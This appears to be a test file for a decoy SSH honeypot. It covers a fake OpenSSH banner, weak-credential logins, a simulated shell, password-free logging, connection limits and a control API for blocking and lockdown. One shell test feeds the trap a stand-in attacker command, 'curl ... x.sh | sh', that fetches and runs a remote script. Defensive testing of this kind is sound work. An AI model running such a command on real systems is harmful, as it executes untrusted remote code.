import { readFileSync, readdirSync } from "node:fs";
import { join } from "node:path";
import { setTimeout as delay } from "node:timers/promises";
import { sshLogLineSchema, type SshLogLine } from "@night-watch/shared";
import { afterAll, afterEach, describe, expect, it } from "vitest";
import type { RunningSshTrap } from "./main.js";
import {
  ShellSession,
  TOKEN,
  cleanTempDirs,
  closed,
  exec,
  login,
  offeredHostKey,
  readIdent,
  refusedEarly,
  silentConnection,
  startTestTrap,
  tempDir,
  testEnv,
} from "./testing/client.js";

const running: RunningSshTrap[] = [];
afterEach(async () => {
  for (const trap of running.splice(0)) await trap.close();
});
afterAll(cleanTempDirs);

async function trapAt(root: string, extra: NodeJS.ProcessEnv = {}, now?: () => number) {
  const trap = await startTestTrap(testEnv(root, extra), now === undefined ? {} : { now });
  running.push(trap);
  return trap;
}

function logLines(trap: RunningSshTrap): SshLogLine[] {
  const dir = trap.config.logDir;
  return readdirSync(dir)
    .sort()
    .flatMap((name) => readFileSync(join(dir, name), "utf8").trim().split("\n"))
    .filter((line) => line !== "")
    .map((line) => sshLogLineSchema.parse(JSON.parse(line)));
}

async function waitFor(check: () => boolean, timeoutMs = 3000): Promise<void> {
  const deadline = Date.now() + timeoutMs;
  while (!check()) {
    if (Date.now() > deadline) throw new Error("timed out");
    await delay(10);
  }
}

function api(trap: RunningSshTrap, method: string, path: string, body?: unknown) {
  return fetch(new URL(path, trap.controlUrl), {
    method,
    headers: {
      authorization: `Bearer ${TOKEN}`,
      ...(body === undefined ? {} : { "content-type": "application/json" }),
    },
    ...(body === undefined ? {} : { body: JSON.stringify(body) }),
  });
}

describe("decoy SSH server", () => {
  it("sends the OpenSSH banner and keeps its host keys across restarts", async () => {
    const root = tempDir();
    const first = await trapAt(root);
    expect(await readIdent(first.sshPort)).toBe("SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5");
    const before = await offeredHostKey(first.sshPort);
    expect(before).toMatch(/^[0-9a-f]{64}$/);
    await first.close();
    const second = await trapAt(root);
    expect(await offeredHostKey(second.sshPort)).toBe(before);
  });

  it("lets in a weak pair, rejects everything else and never logs a password", async () => {
    const trap = await trapAt(tempDir());
    const client = await login({ port: trap.sshPort, username: "root", password: "123456" });
    const result = await exec(client, "whoami; uname -a");
    expect(result.out).toBe(
      "root\nLinux web-prod-01 6.8.0-49-generic #49-Ubuntu SMP PREEMPT_DYNAMIC Mon Nov  4 02:06:24 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux\n",
    );
    expect(result.code).toBe(0);
    client.end();
    await expect(
      login({ port: trap.sshPort, username: "root", password: "correct-horse" }),
    ).rejects.toThrow(/authentication methods failed/);
    await expect(login({ port: trap.sshPort, username: "admin" })).rejects.toThrow();
    await waitFor(() => logLines(trap).filter((l) => l.event === "session_end").length >= 3);
    const lines = logLines(trap);
    const raw = readdirSync(trap.config.logDir)
      .map((name) => readFileSync(join(trap.config.logDir, name), "utf8"))
      .join("");
    expect(raw).not.toContain("123456");
    expect(raw).not.toContain("correct-horse");
    const attempts = lines.filter((l) => l.event === "auth_attempt");
    expect(attempts).toContainEqual(
      expect.objectContaining({ username: "root", password_length: 6, success: true }),
    );
    expect(attempts).toContainEqual(
      expect.objectContaining({ username: "root", password_length: 13, success: false }),
    );
    expect(lines.filter((l) => l.event === "auth_success")).toHaveLength(1);
    expect(lines.find((l) => l.event === "command")).toMatchObject({
      via: "exec",
      command: "whoami; uname -a",
    });
    const connect = lines.find((l) => l.event === "connect");
    expect(connect).toMatchObject({ address: "127.0.0.1" });
    expect(connect?.allowlisted).toBeUndefined();
  });

  it("disconnects after the sixth failed password, like OpenSSH", async () => {
    const trap = await trapAt(tempDir(), { NW_SSH_TRAP_MAX_AUTH_TRIES: "6" });
    const ssh2 = (await import("ssh2")).default;
    const client = new ssh2.Client();
    let tries = 0;
    const done = new Promise<void>((resolve) => {
      client.on("error", () => undefined);
      client.on("close", () => {
        resolve();
      });
    });
    client.connect({
      host: "127.0.0.1",
      port: trap.sshPort,
      username: "root",
      authHandler: (_methods, _partial, next) => {
        tries += 1;
        next({ type: "password", username: "root", password: `guess-${String(tries)}` });
      },
    });
    await done;
    await waitFor(() => logLines(trap).some((l) => l.event === "session_end"));
    const end = logLines(trap).find((l) => l.event === "session_end");
    expect(end).toMatchObject({ reason: "auth_failures", auth_attempts: 6, authenticated: false });
  });

  it("serves an interactive shell with a prompt, line editing and logout", async () => {
    const trap = await trapAt(tempDir());
    const client = await login({ port: trap.sshPort, username: "root", password: "root" });
    const shell = await ShellSession.open(client);
    await shell.waitFor("root@web-prod-01:~# ");
    expect(shell.output).toContain("Welcome to Ubuntu 24.04.1 LTS");
    let mark = shell.output.length;
    shell.send("whoamx\u007fi\r");
    expect(await shell.waitFor("# ", mark)).toContain("root\r\n");
    mark = shell.output.length;
    shell.send("sleep 100\u0003");
    await shell.waitFor("^C", mark);
    mark = shell.output.length;
    shell.send("curl -fsSL http://203.0.113.50/x.sh | sh\r");
    expect(await shell.waitFor("# ", mark)).toContain("curl: (28)");
    mark = shell.output.length;
    shell.send("cd /var/www/html && ls\r");
    expect(await shell.waitFor(":/var/www/html# ", mark)).toContain("index.html");
    const gone = closed(client);
    shell.send("\u0004");
    await shell.waitFor("logout");
    await gone;
    await waitFor(() => logLines(trap).some((l) => l.event === "session_end"));
    const commands = logLines(trap).flatMap((l) => (l.event === "command" ? [l.command] : []));
    expect(commands).toEqual([
      "whoami",
      "curl -fsSL http://203.0.113.50/x.sh | sh",
      "cd /var/www/html && ls",
    ]);
    expect(logLines(trap).find((l) => l.event === "session_end")).toMatchObject({
      reason: "logout",
      commands: 3,
      authenticated: true,
    });
  });

  it("refuses port forwarding, sftp, X11 and agent forwarding", async () => {
    const trap = await trapAt(tempDir());
    const client = await login({ port: trap.sshPort, username: "test", password: "test" });
    const forward = await new Promise<Error | undefined>((resolve) => {
      client.forwardOut("127.0.0.1", 1234, "127.0.0.1", 80, (error) => {
        resolve(error);
      });
    });
    expect(forward?.message).toMatch(/prohibited|failure|open/i);
    const listen = await new Promise<Error | undefined>((resolve) => {
      client.forwardIn("0.0.0.0", 8080, (error) => {
        resolve(error);
      });
    });
    expect(listen).toBeDefined();
    const sftp = await new Promise<Error | undefined>((resolve) => {
      client.sftp((error) => {
        resolve(error);
      });
    });
    expect(sftp).toBeDefined();
    const x11 = await new Promise<Error | undefined>((resolve) => {
      client.exec("id", { x11: true }, (error) => {
        resolve(error);
      });
    });
    expect(x11).toBeDefined();
    client.end();
  });
});

describe("public mode", () => {
  it("warns at start-up and in its log when a connection comes from the Docker gateway", async () => {
    const warnings: string[] = [];
    const trap = await startTestTrap(testEnv(tempDir(), { NW_PUBLIC_MODE: "true" }), {
      gateway: "127.0.0.1",
      warn: (line) => warnings.push(line),
    });
    running.push(trap);
    expect(warnings).toEqual([expect.stringContaining("Docker's gateway here is 127.0.0.1")]);
    await readIdent(trap.sshPort);
    await readIdent(trap.sshPort);
    await waitFor(() => logLines(trap).filter((l) => l.event === "connect").length >= 2);
    const flagged = logLines(trap).filter((l) => l.event === "address_warning");
    expect(flagged).toEqual([
      expect.objectContaining({ address: "127.0.0.1", gateway: true, event: "address_warning" }),
    ]);
    expect(warnings).toHaveLength(2);
    expect(warnings[1]).toMatch(/WARNING.*127\.0\.0\.1, Docker's gateway/);
  });

  it("stays quiet outside public mode", async () => {
    const warnings: string[] = [];
    const trap = await startTestTrap(testEnv(tempDir()), {
      gateway: "127.0.0.1",
      warn: (line) => warnings.push(line),
    });
    running.push(trap);
    await readIdent(trap.sshPort);
    await waitFor(() => logLines(trap).some((l) => l.event === "connect"));
    expect(logLines(trap).some((l) => l.event === "address_warning")).toBe(false);
    expect(warnings).toEqual([]);
  });
});

describe("limits", () => {
  it("caps connections per address and drops idle and silent connections", async () => {
    const trap = await trapAt(tempDir(), {
      NW_SSH_TRAP_MAX_PER_ADDRESS: "1",
      NW_SSH_TRAP_IDLE_TIMEOUT_MS: "1000",
      NW_SSH_TRAP_HANDSHAKE_TIMEOUT_MS: "1000",
    });
    const client = await login({ port: trap.sshPort, username: "root", password: "root" });
    expect(await refusedEarly(trap.sshPort)).toBe(true);
    await closed(client);
    await waitFor(() => logLines(trap).some((l) => l.event === "session_end"));
    const lines = logLines(trap);
    expect(lines).toContainEqual(
      expect.objectContaining({ event: "refused", reason: "per_address" }),
    );
    expect(lines.find((l) => l.event === "session_end")).toMatchObject({ reason: "idle_timeout" });
    // A client that connects and says nothing is dropped at the handshake timeout.
    await silentConnection(trap.sshPort);
    await waitFor(() =>
      logLines(trap).some((l) => l.event === "session_end" && l.reason === "handshake_timeout"),
    );
  }, 10_000);

  it("drops a connection that sends too much input, and survives it", async () => {
    const trap = await trapAt(tempDir(), { NW_SSH_TRAP_MAX_INPUT_BYTES: "4096" });
    const client = await login({ port: trap.sshPort, username: "root", password: "root" });
    const shell = await ShellSession.open(client);
    await shell.waitFor("# ");
    const gone = closed(client);
    shell.send("A".repeat(8000));
    await gone;
    await waitFor(() =>
      logLines(trap).some((l) => l.event === "session_end" && l.reason === "input_limit"),
    );
    // The server is still up.
    const again = await login({ port: trap.sshPort, username: "root", password: "root" });
    expect((await exec(again, "pwd")).out).toBe("/root\n");
    again.end();
  });
});

describe("control API", () => {
  it("blocks and kicks an address, refuses it until the block expires, also after a restart", async () => {
    const root = tempDir();
    let now = Date.now();
    const clock = () => now;
    const trap = await trapAt(root, {}, clock);
    const client = await login({ port: trap.sshPort, username: "root", password: "root" });
    const gone = closed(client);
    const put = await api(trap, "PUT", "/internal/ssh/blocks/127.0.0.1", {
      action_id: "blk-1",
      expires_at: new Date(now + 60_000).toISOString(),
    });
    expect(put.status).toBe(201);
    expect(await put.json()).toMatchObject({ applied: true, kicked: 1 });
    await gone;
    expect(await refusedEarly(trap.sshPort)).toBe(true);
    await trap.close();

    const restarted = await trapAt(root, {}, clock);
    expect(await refusedEarly(restarted.sshPort)).toBe(true);
    const state = await (await api(restarted, "GET", "/internal/ssh/blocks")).json();
    expect(state).toMatchObject({ blocks: [{ action_id: "blk-1", address: "127.0.0.1" }] });
    expect(logLines(restarted)).toContainEqual(
      expect.objectContaining({ event: "refused", reason: "blocked" }),
    );
    now += 60_000;
    const client2 = await login({ port: restarted.sshPort, username: "root", password: "root" });
    client2.end();
    const byAction = await (await api(restarted, "GET", "/internal/ssh/actions/blk-1")).json();
    expect(byAction).toMatchObject({ state: "expired" });
  });

  it("kicks on request and holds a lockdown until it expires", async () => {
    let now = Date.now();
    const trap = await trapAt(tempDir(), {}, () => now);
    const client = await login({ port: trap.sshPort, username: "root", password: "root" });
    const gone = closed(client);
    const kick = await api(trap, "POST", "/internal/ssh/kick/127.0.0.1");
    expect(await kick.json()).toMatchObject({ kicked: 1 });
    await gone;
    const lock = await api(trap, "PUT", "/internal/ssh/lockdown", {
      action_id: "lock-1",
      expires_at: new Date(now + 600_000).toISOString(),
    });
    expect(lock.status).toBe(201);
    expect(await refusedEarly(trap.sshPort)).toBe(true);
    now += 600_000;
    const after = await login({ port: trap.sshPort, username: "root", password: "root" });
    after.end();
    expect(logLines(trap)).toContainEqual(
      expect.objectContaining({ event: "refused", reason: "lockdown" }),
    );
  });

  it("never blocks, kicks or locks out an allowlisted address", async () => {
    const trap = await trapAt(tempDir(), { NW_SSH_ALLOWLIST: "127.0.0.0/8" });
    const put = await api(trap, "PUT", "/internal/ssh/blocks/127.0.0.1", {
      action_id: "blk-allow",
      expires_at: new Date(Date.now() + 60_000).toISOString(),
    });
    expect(put.status).toBe(400);
    await api(trap, "PUT", "/internal/ssh/lockdown", {
      action_id: "lock-allow",
      expires_at: new Date(Date.now() + 60_000).toISOString(),
    });
    const client = await login({ port: trap.sshPort, username: "root", password: "root" });
    expect(await (await api(trap, "POST", "/internal/ssh/kick/127.0.0.1")).json()).toMatchObject({
      kicked: 0,
    });
    expect((await exec(client, "id")).code).toBe(0);
    client.end();
    expect(logLines(trap).find((l) => l.event === "connect")?.allowlisted).toBe(true);
  });

  it("answers health without a token", async () => {
    const trap = await trapAt(tempDir());
    const health = await fetch(new URL("/health", trap.controlUrl));
    expect(await health.json()).toMatchObject({
      service: "ssh-trap",
      status: "ok",
      boot_id: trap.bootId,
      lockdown: false,
    });
  });
});
